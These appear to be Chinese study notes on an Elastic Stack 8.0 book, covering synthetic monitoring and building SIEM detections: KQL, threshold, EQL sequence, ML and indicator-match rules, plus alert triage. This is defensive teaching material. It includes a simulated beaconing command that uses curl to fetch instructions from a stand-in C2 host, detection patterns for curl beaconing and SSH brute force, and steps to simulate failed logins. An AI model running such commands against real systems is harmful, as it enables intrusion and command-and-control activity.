- 第 6 章用 **Heartbeat** 监控 **uptime 与服务可用性** —— 主要是**用预定义请求 payload 监控基于 HTTP 的服务并断言服务的响应**，从而让工程师确信其服务可用且按预期响应。
- **Synthetic monitoring 更进一步：为你的服务运行一个基于浏览器的 monitor**，让你能够**定义与 web 应用的完整用户交互，并随时间自动验证功能**。

**Uptime app 显示所有可用的 uptime monitor**，包括 Recipe Search Service 应用的**两个 synthetic monitor**。

**创建 synthetic monitor**（p362-363）：

- **通过给 Fleet policy 添加 synthetics integration 来创建**。policy 的设置与配置详情及一些示例测试见：`https://www.elastic.co/guide/en/observability/8.0/synthetics-quickstart-fleet.html`

> [!warning] Note（p362，重要）
> **基于浏览器的 synthetics 监控功能需要额外依赖**（包括 **Chromium sandbox** 与用于监控逻辑的 **Playwright**）。
> **这些依赖只在 Elastic Agent Docker 镜像的 `*-complete` 变体中可用。**

```bash
docker run \
  --env FLEET_ENROLL=1 \
  --env FLEET_URL=https://<URL>:443\
  --env FLEET_ENROLLMENT_TOKEN=<Token>\
  --rm docker.elastic.co/beats/elastic-agent-complete:7.15.0
```

> [!warning] 版本不一致（p362）
> 本书是 8.0，但原书这里用的镜像标签是 **`elastic-agent-complete:7.15.0`** —— **与全书 8.0 的版本基调不一致**，属原书遗留（synthetics 在 8.0 时刚 GA）。实际使用请按你集群版本选择对应标签。

**两个示例 monitor**（`Chapter11/synthetics` 目录）（p362）：

| 文件 | 行为 |
|---|---|
| **`search-inline-test.js`** | **导航到 HTML 前端** → **配置后端 ES 集群与 APM server 详情** → **搜索词 "chicken"** → **校验应用返回了一个鸡肉食谱的结果** |
| **`search-typo-inline-test.js`** | 同样配置前端 → **搜索词 "chocken"** 以测试**搜索词建议功能** → **校验返回了搜索词 "chicken" 的建议** |

> [!info] 建议复习原书图表：第 361 页 - 图 11.29 Available uptime monitors；第 363 页 - 图 11.30 Uptime details and history for a synthetic monitor；图 11.31 Steps and screenshots for a synthetic test
> 核心结论：**Synthetic 测试会把测试中运行的每一步都记录下来，并附上截图或动画**以证明功能按预期工作；**点击一条历史记录即可下钻查看测试的各个步骤**。**还能看到测试期间从网页采集的详细性能分解**，用于进一步排障与分析。

#### 11.5 Summary（p364）

> [!question] 第 11 章自测
> 1. 99.9% SLA 对应每年多少允许停机时间？对 SRE 意味着什么？
> 2. 现代环境的三个观察及其对 SRE 的含义？
> 3. Monitoring 与 Observability 的区别？实施后能做到的 4 件事？MTTD / MTTR 分别是什么？
> 4. 可观测性的四大方面？metrics / logs / traces 各自的定义与价值？
> 5. 为什么光有 metrics 不够、必须要有 logs？（用支付失败的例子说明）
> 6. Traces 采集哪 4 类活动？分布式追踪的关键特性？
> 7. RUM 提供哪些指标？Uptime monitoring 与 Synthetic monitoring 的区别？举例说明为什么光有 uptime 不够。
> 8. OpenTelemetry 的定位？Elastic 对其支持情况？
> 9. 基础设施层 4 类组件及其关键可见性点（各举 2-3 条）？
> 10. 配置 AWS 模块的 5 个步骤？采集 agent 的高可用建议？
> 11. 平台层 3 类平台及其关键数据集？为什么 K8s 需要 `kube-state-metrics`？
> 12. Elastic Agent 以什么形式部署到 K8s？需要更新哪两个环境变量？
> 13. 多地/多云消费平台服务的 2 条额外考虑？数据为什么要归一化到 ECS？
> 14. 主机/OS 层能采到哪 3 类数据？System 模块 vs OS 专属模块的分工与启用策略？
> 15. 监控软件 workload 时，SRE 关心的 6 类信息？关键依赖组件的 5 个数据点？
> 16. 工程师应能回答的 7 个问题？
> 17. 启用开箱即用 ML job 的 5 步？
> 18. APM 的数据链路？APM 数据的 4 大分类？富化的 4 类信息？
> 19. APM agent 最小配置 4 项？两个自定义埋点函数及所在行号？
> 20. K8s 部署中 4 类资源各自作用？base64 编码 secret 的命令？
> 21. APM 调查链（Services → 概览 → transaction → trace → 修复 → 验证）？本例中异常事务耗时是正常的多少倍、耗时多少 ms？正常事务耗时多少？
> 22. Synthetic monitoring 的额外依赖？为什么必须用 `*-complete` 镜像？两个示例测试各验证什么？

---

### 第 12 章 Security Threat Detection and Response Using the Elastic Stack（p366）

> [!abstract] 本章主线
> 上一章讲如何用 Elastic Stack **集中日志、指标与其他遥测源**以更好地观察与理解环境。**栈的规模与可扩展性使其能采集海量数据用于搜索、分析以及在数据之上构建自定义用例**。**安全团队有着非常相似的数据采集与可见性需求**，这使得 Elastic Stack 成为**安全分析、威胁检测、调查与响应工作流**的理想平台。

**现代企业的三个观察及其对安全团队的含义**（p366-367，必背）：

| 观察 | 含义 |
|---|---|
| **1. 企业有庞大的数字化足迹，跨多个地域与基础设施提供商** | 组织在全球范围内**对维护与客户的数字化互动投入空前**（大量借助云技术）→ **潜在网络威胁与攻击的面也随之增大**。安全团队**需要能扩展其监控与防御方式**。**借助技术提升可见性、集中化采集与分析**，对实现这一点大有帮助 |
| **2. 对手高度专业化且动机强烈，利用定向技术攻破安全控制** | 网络犯罪团伙**集体投入建设与维护高质量工具、情报与流程**，并**积极协作共享目标系统中的漏洞与利用**（出于经济或意识形态动机）。**对网络罪犯而言，成功战役的关键是在初次入侵后快速行动以执行攻击**。**对防御方而言，抵御攻击需要对安全控制与监控采取分层 approach，以缩小环境中任一漏洞的爆炸半径（blast radius）**。**此外必须部署足够的能力以最小化 MTTD 与 MTTR** |
| **3. 老练的攻击者以隐身模式长期运作以规避检测** | 资源充足的攻击可以持续很长时间。**已有报告确认存在攻击者能在目标系统中维持访问达数年之久才被发现的情况**。安全团队**需要长期的数据留存与分析能力**以有效检测此类战役，同时**还要满足政府与监管机构对最低数据留存的强制要求**，以支撑令人满意的 incident response |

> [!tip] 本章覆盖（p367）
> - Approaching threat detection and response capability building for your organization
> - Leveraging security logs, metrics, and telemetry in your SIEM for threat detection
> - Implementing endpoint security controls across your hosts（end-to-end visibility / detection / response）

**本章技术路线**（p367）：用 **Elastic Agent 在你的基础设施上实施端点安全控制**；并用 **SIEM 平台在环境各层的安全遥测上实施威胁检测、分析与告警**。

> [!note] 本章范围声明（p371）
> **本章主要关注技术控制**（但也会涉及人与流程的投入）。

#### 12.1 Technical requirements（p367）

- 代码：`https://github.com/PacktPublishing/Getting-Started-with-Elastic-Stack-8.0/tree/main/Chapter12`
- 本章示例**建立在第 10 章为 Recipe Search Service web server 配置的环境之上**。

#### 12.2 Building security capability to protect your organization（p367）

**背景**（p367）：安全团队负责现代组织中**最重要、影响最大**的一些能力。随着业务上网，**普通用户变得更有技术意识、更在意线上隐私与安全**。企业不仅要**提供卓越客户体验、全天候高可用与韧性**，还**必须在保护客户安全与隐私的前提下做到这一点**。另一方面，**竞争对手、罪犯与对手**越来越多地**利用攻击性安全实践**来**扰乱业务运营、获取敏感研究与知识产权、损害市场品牌声誉**。

##### 12.2.1 Confidentiality（p368）

**CIA 三要素**（p368）：Confidentiality（机密性）、Integrity（完整性）、Availability（可用性）。

> [!info] 建议复习原书图表：第 368 页 - 图 12.1 The CIA triad for security
> 核心结论：**阅读每个原则及相关安全控制时，要同时思考如何用 logs、metrics 与 security telemetry 来构建相应的安全能力** —— 本章的组织逻辑就是"CIA 三元组 × 数据能力"。

**Confidentiality 的含义与实践**（p368）：

- **保护数据免遭未授权访问**。**数据常常包含私人、敏感或个人身份信息**。**由于我们的线上足迹广泛，对手可以非常快速有效地把私人用户信息武器化。**某些系统还可能**具有商业或国家敏感性**，其中安全控制的失守会**对一大群人造成严重后果**。
- **保持数据机密性 = 定义哪些实体可以访问系统，包括它们拥有的访问级别以及它们能对该系统上的数据做什么。**
- **实践上通过"认证用户以确认其身份 + 确认其被授权访问或操作所涉数据"来实现。**

**常见的机密性与安全访问控制手段**（p368-369，10 条，建议背）：

1. **身份提供商与目录服务**，集中用户身份及其所拥有的访问权限
2. **在妥善分段的网络上的网络访问控制策略**，定义谁可以访问什么网络
3. **高熵的私有凭据与公钥认证机制**，以及**适当使用多因素认证控制**
4. **围绕组织资产严密定义的安全边界**，带**明确的 ingress/egress 点**
5. **持续审计与扫描资产**以验证所用端口与协议
6. **实施网络安全监控与入侵检测/预防控制**
7. **审计用户/管理员对客户数据的访问**，**运用最小权限原则**以最小化用户可能拥有的访问级别
8. **基于行为的威胁检测与安全分析**，以**主动检测并阻止未授权访问**
9. **定义明确的 workload 安全策略与自适应控制机制**，以审计与监控关键基础设施上的用户活动（**可包括在敏感基础设施上工作时为管理员实施 challenge/response 工作流**）
10. **实施数据丢失/泄露预防控制**，通过**分析流入/流出环境的数据量**
11. **审计、扫描与测试应用代码**，**包括任何依赖或供应链风险**中的漏洞

##### 12.2.2 Integrity（p369）

**含义**：**安全中的完整性意味着未授权的或外部的参与者不能更改、破坏或修改系统上的数据或配置**。
**完整性还可被扩展为包括"撤销经授权人员所做的任何修改"。**
**维护数据、系统或配置的完整性，意味着你的系统将以健壮、有韧性且可预测的方式运行。**

**常见的与系统完整性相关的安全控制**（p369，4 条）：

1. **为环境中的关键组件维护详尽的审计追踪或日志**（**最好放在一个集中式平台上以做分析与调查**）
2. **对关键信息使用复制，或使用容错/高可用数据存储**；**对关键数据做适当的备份与归档**
3. **监控环境中关键文件与二进制文件的完整性** —— 包括**内部软件包/容器仓库**以及**基础设施主机上操作系统保留的目录**
4. **利用有效且高效的变更控制流程**，带**所做变更、受影响系统、以及（如适用）回滚措施的审计追踪**（**这涵盖 DevOps 团队的 CI/CD pipeline 等**）

##### 12.2.3 Availability（p370）

**含义**：**可用性意味着数据、系统或服务对授权方或最终用户保持随时可用**。
**可用性还可被扩展为"实施适当的服务质量（QoS）控制，使共享环境的用户不能降低其他使用该系统的用户的体验"。**
**维护可用性意味着系统可被按设计意图使用。**

**确保系统可用性的安全控制**（p370，4 条）：

1. **部署网络或应用防火墙**以缓解**可能影响平台可用性的（分布式）拒绝服务攻击**
2. **使用高可用、可扩展且容错的应用架构**，以确保应用在**峰值负载、环境升级/变更、或基础设施故障**期间保持可用
3. **部署故障转移或冗余系统**，在主环境不可用时启用
4. **实施服务质量、API 或存储配额与限流控制**，以确保用户**不会恶意地或无意地**影响系统对其他人的可用性

**设计有效安全能力时，除技术外还要考虑人、流程与技术如何协同**（p370-371，5 条）：

1. **主动且持续地检测并预防已知安全威胁**
2. **持续监控、分析并实时高亮潜在恶意行为**，供安全分析师调查。**你的 SIEM 理想情况下应使用历史数据/趋势、威胁情报信息与统计建模**，以**提供丰富的告警上下文**帮助分析师分诊与调查
3. **允许进行广泛的安全调查与狩猎活动**（**无论是在时间跨度还是数据源覆盖面上**），帮助团队**理解一次事件的影响**或**识别环境中的新威胁向量**
4. **启用协作与数据共享机制**，帮助团队发起**有效且恰当的 incident response**
5. **报告组织不断演进的安全态势**，捕获**攻击趋势、安全分析师资源利用率、控制或策略的应用结果**等信息

> [!info] 建议复习原书图表：第 371 页 - 图 12.2 Core SOC capabilities
> 核心结论：SOC（Security Operations Center）的核心能力由"**人（协作/调查）+ 流程（响应/报告）+ 技术（检测/分析）**"三部分构成；本章主讲技术，但不否认另外两者的投入。

#### 12.3 Building a SIEM for your SOC（p371）

**SIEM 的价值**：**SIEM 解决方案能帮助安全团队把来自组织各处的日志、指标与其他安全遥测源转化为可行动的洞察**。这些洞察帮助团队达成一系列 SOC 目标，包括**检测与修复威胁、理解其安全态势、调查问题、以及保持符合适当的策略与标准**。

> [!info] 建议复习原书图表：第 372 页 - 图 12.3 Requirements of a SIEM platform
> 核心结论：SIEM 平台的需求围绕"**采得全、存得久、查得快、检得出、响应得动**"展开；本章后续各节正是对这五项的逐一展开。

##### 12.3.1 Collecting data from a range of hosts and source systems（p372）

**为什么"广采集"是 SIEM 的力量来源**：**一个配置得当的 SIEM 之所以强大，是因为它能从环境中采集种类广泛的数据** → 给安全团队**一个单一窗格（single pane of glass）**来观察环境、检测潜在威胁并调查其影响。

**常见的高质量安全数据来源**（p372，4 类）：

1. **运行不同操作系统**（Windows、macOS、Linux 等）**与系统架构**（ARM、x86、x64 等）的**端点主机**
2. **运行在本地或云环境不同部分的、可能有严格网络分段/通信控制的** **基础设施主机**
3. **网络设备**，如**防火墙、代理、CDN、VPN 网关、邮件**等
4. **云或 SaaS 数据源**，包括**云提供商日志、生产力/协作工具、云上邮件**等

**采集手段**（p373）：**既应能利用安装在主机上的采集 agent（如 Beats 与 Elastic Agent），也应能利用常见的数据聚合与流式机制（Syslog/Rsyslog、Windows Event Forwarding、Netflow 等）**，具体取决于数据源与数据量。

**统一数据模型（再次强调 ECS）**（p373）：

> **把数据接入 SIEM 时，确保数据符合某种统一数据模型或 schema 很重要。**
> **Beats 或 Elastic Agent 上所有开箱即用的 integration 都会自动把数据转换成 ECS。**
> 这让团队能够**通过轻松搜索与关联事件来把跨不同系统的活动拼接起来，而无需学习设备专属的 schema 与字段名。**

- ECS 文档：`https://www.elastic.co/guide/en/ecs/current/ecs-reference.html`
- 支持的集成全清单：**`https://www.elastic.co/integrations`**
- 各集成的文档（前置条件、配置参数、示例）：**`https://docs.elastic.co/en/integrations`**
- 采集与接入详见第 6-9 章

**本章实操：给 Recipe Search Service web server 装 Elastic Agent 并加 6 个 integration**（p374-375）：

| Integration | 作用 |
|---|---|
| **Auditd** | 从 Linux 主机的 **audit daemon** 采集日志。Auditd 监控**与身份（用户/组）、登录事件、进程执行事件**等相关的事件 |
| **Linux** | 采集 **Linux 主机专属的日志与指标**。**该模块补充 System 模块采集的通用主机数据** |
| **Endpoint Security** | 在该 Elastic Agent 实例上**启用 EDR 功能**。**可检测并预防 malware 与 ransomware 等威胁，同时生成丰富的主机遥测用于安全分析**（详见本章后面） |
| **Nginx** | 从服务 Recipe Search Service 网站的 **Nginx web server 实例采集日志与指标** |
| **Osquery Manager** | 允许**用 Elastic Agent 对操作系统做 ad hoc 查询与埋点** |
| **System** | 采集**主机级日志与指标**，提供**系统事件、资源利用率与活动的详细可见性** |

> [!info] 建议复习原书图表：第 374 页 - 图 12.4 Data collection using agents and ETL tools；第 375 页 - 图 12.5 Elastic Agent data collection policy for Webserver hosts；第 376 页 - 图 12.6 Elastic SIEM Overview page
> 核心结论：**一个 policy 上叠加 6 个 integration 就覆盖了"审计 + OS 专属 + EDR + Web + 即席查询 + 通用系统"六类数据**——这正是"SIEM 采得全"的具体落地方式。

**Packetbeat（补充网络层）**（p375-376）：

- 在主机上安装 **Packetbeat** 以采集并解码**网络包与协议级数据**，进一步增强环境可见性。
  安装配置：`https://www.elastic.co/guide/en/beats/packetbeat/8.0/packetbeat-installation-configuration.html`

> [!warning] Note（p376，重要限制）
> **Packetbeat 必须直接安装在主机上** —— **在本书写作时，Elastic Agent 尚不提供包采集功能。**

- Packetbeat 应配置为**从主机所有接口采集网络流日志**，并**解码常见协议，包括 icmp、dns、http、tls**。示例配置在代码仓库的 `packetbeat.yml`。
- 完成后应能在 **Kibana Security 方案的 Overview 页面**看到事件。

**监控采集管道自身的健康**（p376，容易被忽略但很重要）：

> **真实环境不是静态的，你采集与埋点数据的方式也不是。** **API 与日志文件格式可能变化**，**设备可能引入需要额外埋点的新功能**，**或者你可能有数据源不时处于错误状态**。
> **值得思考你将如何监控数据采集管道的健康与完整性**，以确保你**对资产有完整且持续的可见性**。
> **可视化日志量的 dashboard，以及当日志量剧烈变化时触发的告警，是朝这个方向迈出的良好起点。**

##### 12.3.2 Monitoring and detecting security threats in near real time（p376）

**核心命题**：**让数据流入 SIEM 平台只是构建 SOC 的一半战斗**。**为你的环境设计高质量的安全检测，是值得投入时间与资源的重要领域**，以最大化你的 SIEM 能力价值。

**好检测的两个维度**（p376，必背）：

| 维度 | 含义 |
|---|---|
| **Coverage（覆盖面）** | 检测**在时间段与数据源子集上撒的网足够宽**，能找出**所有潜在威胁** |
| **Fidelity（保真度）** | 检测产生的告警**有足够高的置信区间**，使它们**从分析师视角值得调查** |

> [!warning] 为什么 fidelity 重要（p376）
> **分析师的时间与资源常常稀缺**；**产生大量误报的检测会迅速压垮安全团队，并导致对检测能力失去信心。**

**威胁建模框架：MITRE ATT&CK**（p376-377）：

- **SIEM 检测是你更广泛安全控制的一部分**，思考它们**如何融入你的威胁建模与分层安全控制策略**很重要。
- **MITRE Attack（即 MITRE ATT&CK）** 是一个**用于对你环境中的对手行为建模的知识库**。它用 **tactics（战术，即对手目标）** 与 **techniques（技术，即这些目标可能如何达成）** 来表示你环境的攻击面。
- 这类框架的价值：**不仅能理解你需要在哪些领域投入检测或控制**，还**提供了关于攻击程序、检测机制与修复措施的、有良好文档记录的示例**。
- 官网与矩阵：**`https://attack.mitre.org/`**

> [!info] 建议复习原书图表：第 377 页 - 图 12.7 MITRE techniques for credential access
> 核心结论：**Credential Access（凭证访问）是一个 tactic（对手目标）**，其下的 technique 包括 **Brute force**；而 **password guessing、cracking、spraying、stuffing** 都是对"对手使用该 technique"的文档化引用。
> **Elastic SIEM 上的检测可绑定到 1 个或多个 MITRE 威胁** —— 这给安全分析师在分诊或调查告警时提供了**强大的知识库与参考点**。

**Elastic SIEM 支持的检测规则类型**（p378-387，共 6 类）：

| # | 规则类型 | 语言/机制 |
|---|---|---|
| 1 | **Custom queries（自定义查询）** | **KQL** |
| 2 | **Threshold-based rules（阈值规则）** | **KQL** + 阈值 + 可选分组字段 |
| 3 | **Event correlation / sequence detections（事件关联与序列检测）** | **EQL（Event Query Language）** |
| 4 | **Machine learning based rules（基于 ML 的规则）** | ES anomaly detection job |
| 5 | **Indicator match rules（IOC 匹配规则）** | 威胁情报 indicator 索引 |
| 6 | （预置）**Prebuilt detection rules** | 随 integration 提供，按 tag 分组 |

###### 1. Custom queries（p378）

- 用于**查找环境中某种特定行为或活动**。**检测可跨一组数据源运行，但实际活动必须限于单个事件。**
- **示例场景**：**若你有内部自建 DNS，你可能想检测所有到互联网 DNS 服务器的 DNS 活动** —— 这可能指示**潜在的错误配置**，或**试图绕过你的内部 DNS 服务器**（从而降低你对 DNS 活动的可见性）。**恶意软件也可能使用外部 DNS 服务器从你的环境中窃取信息。**
- **可用 KQL 语法定义自定义规则**：

```
event.category:(network or network_traffic) and (event.type:connection or type:dns) and (destination.port:53 or event.dataset:zeek.dns) and
source.ip:(
    10.0.0.0/8 or
    ...
) and
not destination.ip:(
    10.0.0.0/8 or
     ...
)
```

- KQL 参考：`https://www.elastic.co/guide/en/kibana/8.0/kuery-query.html`

> [!note] coverage 与 fidelity 是怎么同时拿到的（p378）
> **因为你的数据在共同的 schema（ECS）中，该查询可以轻松运行在 SIEM 上所有 Packetbeat、Filebeat 及相关日志事件上** → **给你广泛的覆盖面**；
> **而 source 与 destination IP 的集合通过把内部网段排除在检测之外，给你的检测更高的保真度。**
>
> 实操：到 **Security app 的 Rules 标签**，**参考 `dns-to-internet.ndjson` 文件创建该检测**。
> **规则可从 Kibana 的 Rules 界面导入**：点 **Import Rules** 按钮并选择规则定义文件。

**规则的通用属性**（p379）：**所有规则都有描述、该检测的关联严重性与风险评分、参考 URL（含映射的 MITRE ATT&CK 威胁）、以及误报示例。**
**规则按预定义调度运行**（由数据量、性质与敏感性决定）。**额外的 look-back 时间有助于确保在摄入延迟的情况下规则没有漏掉数据。**

> [!info] 建议复习原书图表：第 379 页 - 图 12.8 SIEM detection rule for DNS activity to the internet
> 核心结论：**一条"好规则"不只是查询，还必须有 severity / risk score / MITRE 映射 / 误报说明 / 调度与 look-back** —— 这五项是检测工程的标准交付物。

###### 2. Threshold-based rules（p379）

- **阈值规则用于检测"某事件发生的次数满足一个预定义阈值"**。
- **与自定义查询一样，可用 KQL 定义实际感兴趣的事件**。**在求值阈值之前，事件可选择先按数据中的一个字段分组。**
- **示例**：**一次失败的 SSH 认证尝试本身并不必然指示不期望的或恶意的活动**；但**5 分钟内 100 次失败尝试**就可能指示**潜在的暴力破解活动**，值得安全分析师关注。
- 实操：**参考 `ssh-bruteforce-attempt.ndjson` 实现该阈值规则**；保存并激活后，**用错误的用户名 SSH 登录你的 Linux web server，重复失败尝试 20 次**以模拟检测，然后等待检测出现在 **Alerts 标签**。

> [!info] 建议复习原书图表：第 380 页 - 图 12.9 Defining a threshold rule
> 核心结论：**"单次事件无害、频次异常才有害"是阈值规则的典型适用场景**；分组字段（如按 `source.ip` 或 `user.name`）决定了阈值是在"全局"还是"每个实体"上计数。

###### 3. Event correlation and sequence detections（p381）

- **事件关联与基于序列的检测让团队能够跨多个数据源查找特定的事件序列或链条**以检测安全威胁。
- **该检测使用 EQL（Event Query Language）** —— 一种**专为安全用例设计的简单查询语言**，允许**表达环境中不同事件之间的关系**。
- EQL 文档：`https://www.elastic.co/guide/en/elasticsearch/reference/8.0/eql.html`

**场景 A：一次可能成功的 SSH 暴力破解攻击**（p381-382）

> 前面的阈值规则**只指示了"尝试访问凭证"，并不指示"成功入侵"**。**这正是基于序列的检测能帮助设计高保真检测的地方。**
> 该检测应在**"若干次失败的 SSH 尝试之后，短时间内出现一次成功的登录事件"**时触发。
> MITRE 技术：**`https://attack.mitre.org/techniques/T1110/`**

```eql
sequence with maxspan=15s
      [ authentication where event.dataset == "auditd.log" and auditd.log.op == "login" and event.outcome == "failed"]
      [ authentication where event.dataset == "auditd.log" and auditd.log.op == "login" and event.outcome == "failed"]
      [ authentication where event.dataset == "auditd.log" and auditd.log.op == "login" and event.outcome == "failed"]
      [ authentication where event.dataset == "auditd.log" and auditd.log.record_type=="USER_AUTH" and event.outcome == "success"]
```

> [!note] EQL 的两个要点（p382）
> 1. **由于 EQL 是一种基于事件的语言，序列由 event category 表达**（**即 ECS 中的 `event.category` 字段**）。本例中我们看的是 web server 上 **auditd dataset 的认证事件**。
> 2. 该查询会返回**在 15 秒跨度内，三次失败认证尝试之后紧跟一次成功登录事件**的任意事件序列。
>
> 实操：**参考 `potentially-successful-ssh-bruteforce.ndjson` 实现**；激活规则后**模拟"失败 SSH 登录尝试 + 一次成功尝试"**即可看到告警。

**场景 B：用可能已被攻陷的账号向外网 web server 做 beacon（信标）**（p383）

> 场景：**暴力破解获得的凭证访问权被用来连接外部攻击者基础设施**。
> **恶意软件常使用 HTTP 或 DNS 等常见协议与 command-and-control（C2）基础设施通信**，以**窃取数据、取回指令、或评估 kill switch 条件**。
> 本场景中，**登录后，攻击者使用主机操作系统上的标准工具（standard tools）连接外部基础设施，同时规避检测与安全工具** —— 这也被称为 **living off the land（就地取材）**。**Curl 被用来连接环境外的恶意 web server，随后下载一个含指令的文件。**

```eql
sequence
      [ authentication where event.dataset == "auditd.log" and auditd.log.op == "login" and event.outcome == "success"]
      [ process where process.name == "curl" and process.args in ("www.malicious-site.com", "www.some-external-url.com")]
      [ file where process.name == "bash" and event.type=="creation" and file.extension in ("txt", "xml", "zip")]
```

实操：**参考 `potentially-compromised-account.ndjson` 实现**；登录主机并执行以下命令模拟检测：

```bash
curl www.candc.biz > instructions.txt
```

→ 规则应在几分钟后生成告警。

> [!info] 建议复习原书图表：第 381 页 - 图 12.10 Sequence of events for successful brute force attack；第 382 页 - 图 12.11 Detection alert for brute force activity；第 383 页 - 图 12.12 Sequence of events for malware beaconing using compromised credentials
> 核心结论：**序列检测把"多个弱信号"合成"一个强信号"** —— 单个 `curl` 无害、单次登录成功无害，但"登录成功 → curl 外部站点 → bash 创建 txt/xml/zip"这个链条就是高保真的入侵指示。**这是提升 fidelity 而不牺牲 coverage 的正解。**

###### 4. Machine learning based rules（p384）

- **Elastic ML 特性可在时序数据（含日志、指标与安全遥测）上运行异常检测 job**。
- **虽然基于规则的方法对检测已知威胁有用，但用 ML 做异常检测是寻找环境中"标准行为的变化"的好办法，以凸现未知但可能恶意的威胁。**
- **部分数据集成自带开箱即用的 ML job**，帮助团队起步做基于 ML 的安全检测。

**场景：恶意用户攻陷了 web server 的凭证**（p384）：

> **恶意用户的行为画像将与服务器管理员截然不同。**潜在差异包括：
> 1. **不同的登录/访问时间**（对手可能在不同时区工作，或**刻意避开与管理员同时工作**以规避检测）
> 2. **从与大多数员工不同的 IP 段或地理位置**连接你的基础设施
> 3. **在服务器上使用不同的命令或工具**
> 4. **不同的数据流入/流出量**（因为要下载执行攻击的工具，或要窃取敏感数据）
>
> **使用 ML job 可以在无需创建并维护大量低保真检测规则的情况下，就此类活动向分析师发出告警。**

**实操**（p384-385）：

- 本例创建**一个异常检测 job 来查找 web server 主机上的罕见进程（rare processes）**。
- **把该 ML job 加入 `security` jobs 组**，以使其对 SIEM 可用。
- 之后可**创建一个基于 ML 的检测规则，对 ML job 发现的异常发出告警**；**可定义一个 anomaly score 阈值来过滤掉低置信度的异常。**

> [!info] 建议复习原书图表：第 385 页 - 图 12.13 Heatmap of rare command anomalies on the Recipe Search Service host；第 386 页 - 图 12.14 Implementation of a machine learning based detection rule
> 核心结论：**"把 ML job 加入 security 组 → 再建一条 ML 检测规则引用它"是两步走**；**直接把 ML 异常当告警会淹没分析师，所以要用 score 阈值过滤**。

> [!note] Building block alerts（p385，重要概念）
> **鉴于这类 job 可能产生大量告警，可考虑在规则定义中把它配置为 building block alert（构建块告警）。**
> **Building block 告警不会出现在告警 UI 上**，用于表示**低风险检测**。
> **一个总览性的检测规则可以对某主机或用户的多个 building block 告警采取行动**，从而**创建出一个高保真检测**。
>
> 实操：**参考 `detects-rare-processes-on-hosts.ndjson` 实现**；应在 SIEM 告警界面看到**有罕见进程异常的主机**产生告警。

###### 5. Indicator match rules（p386）

- **Indicator match 规则用于检测并告警环境中的 IOC（Indicators of Compromise，失陷指示器）。**
- **IOC 指恶意活动的证据**，可用于**识别是否发生了入侵，以及入侵的严重程度与范围**。
- **Indicator match 检测类型可被配置为与任何类型的 indicator 数据集协同工作。**
- **有一个威胁情报模块可用于从一系列开源 API 与情报平台摄入 IOC feed。**

**实操**（p386-387）：

- **URL Abuse** 是一个**基于 web 的恶意 URL 共享平台**，是**检测潜在恶意网络目的地**的有用 feed。**配置 Filebeat 或 Elastic Agent 把 URL feed 摄入你的 SIEM**（`threatintel.yml` 可作为接入该数据集的参考）。
- **参考 `url-ioc-match.ndjson` 配置一条 indicator match 规则**：**源字段 `url.full` 可在 indicator mapping 区映射到 `threatintel.indicator.url.full`**。若在你的日志或遥测中发现**到恶意 URL 的任何活动**，规则应生成告警。

> [!warning] Note（p387，必背）
> **使用 indicator matching 做检测是一种"反应式（reactive）"控制**，**其效果只取决于 indicator 数据的时效性与有效性**。
> **因此 indicator matching 只应被用来"验证或确认入侵已经发生"，而不应作为主要的检测机制。**

###### 6. 预置规则与规则管理（p388）

- **虽然每个环境都是独特的、成熟的团队应构建并维护与其业务相关的检测，但 Elastic Security 为各种受支持的数据集成提供了数百条预置检测规则。**
- **规则用 tag 分组，便于按你已接入的数据管理与激活。**
- **只要你的数据在 ECS 中，即使在自定义数据源上也可以利用这些预置规则**，以在构建 SIEM 时**快速提升你的威胁检测态势**。
- 界面还允许安全团队**管理与监控规则，以确保检测按预期成功运行**。

> [!info] 建议复习原书图表：第 387 页 - 图 12.15 Detection alert for an indicator match rule；图 12.16 Alert details flyout for a threat intelligence alert；第 388 页 - 图 12.17 SIEM rules management and monitoring interface
> 核心结论：**成熟的 SIEM 应能"清晰识别恶意行为、执行安全策略与最佳实践、并用分析凸现隐蔽而老练的对手行为"**；**预置规则 + ECS 合规的自定义数据**是快速达成这一点的杠杆。

##### 12.3.3 让分析师协同工作与调查（p389）

> [!note] 核心考点
> **高质量的检测告警只有在安全分析师能"快速理解告警含义 → 调查确认是否构成事件 → 及时妥善响应"时才有价值。**

**告警分诊（triage）**（p389）：

- 告警显示在 SIEM UI 的 **alerts table** 中用于分诊。
- **Alert trends** 提供**告警随时间的流行度与分布**上下文。
- 分析师可以**按不同维度对告警分组**（如 username、host、关联的 tactic/technique 等），以便挑选要处理的告警。

> [!info] 建议复习原书图表：第 389 页 - 图 12.18 SIEM alerts interface
> 核心结论：**告警列表 + 趋势 + 多维分组**是分诊的三件套，决定分析师能否在有限带宽内优先处理正确告警。

**调查流程**（p390）：

1. **从 alert details 页面查看告警详情与高层 metadata**。
2. **在告警的 `Table` 标签页下查看原始事件数据（raw event data）**。书中示例：在 Recipe Search Service web server 的端点上识别出的 malware 告警。
3. **使用 SIEM 的 timeline 功能调查**：timeline 是一个可视化工具，帮助分析师**向数据提出正确的问题**，快速聚焦环境中的相关事件。
4. **把感兴趣的字段拖放到 query builder**，即可看到事件时间线。
5. **假设被确认、所需数据收集完毕后，timeline 可被保存并附加到 case**。

> [!info] 建议复习原书图表：第 390 页 - 图 12.19 Alert details flyout for a malware prevention alert；第 391 页 - 图 12.20 Timeline investigation interface for the malware alert
> 核心结论：**"拖字段 → 看时间线 → 存时间线 → 挂到 case"** 是 Elastic SIEM 调查的标准动作链。

**Case（案例）与协同**（p391）：

| 能力 | 说明 |
| --- | --- |
| 团队协同 | case 用于团队内部协同，**集中记录 notes 与 comments** |
| 证据挂载 | **Timeline 与 Kibana 可视化都可以附加到 case**，用于支撑你的假设 |
| 外部推送 | case 可推送到 **Jira 或 ServiceNow** 等外部系统，用于工单、报告与组织内的事件响应工作流 |

**检测调优（tuning）**（p391）——**调优是检测工程与分析师调查之间的反馈闭环**：

- **细化检测规则**：收紧查询范围以降低噪声。
- **添加 exception（或例外列表）**：告诉 SIEM 在某些场景下忽略告警。
- **调整 severity 与 criticality**：反映环境、控制措施与风险态势的演变。

> [!tip] 实战要点
> **有效的调优能形成"detection engineering ↔ analyst investigation"的反馈循环**，持续提升检测控制的有效性与团队对它的信心。

##### 12.3.4 应用威胁情报与数据富化，为告警赋予上下文（p392）

- **告警信息中的上下文可以大幅缩短分析师理解"这个告警对我的环境与安全态势意味着什么"的时间**；同时有助于**分诊与优先级排序**（分析师带宽有限、告警存在噪声，不可能处理完所有告警）。

**方式一：摄入威胁情报 feed**（p392）

- Elastic **threat intelligence module** 可摄入多种情报 feed，为告警带来更多上下文。
- 书中给出该模块可用的各类情报数据仪表盘：

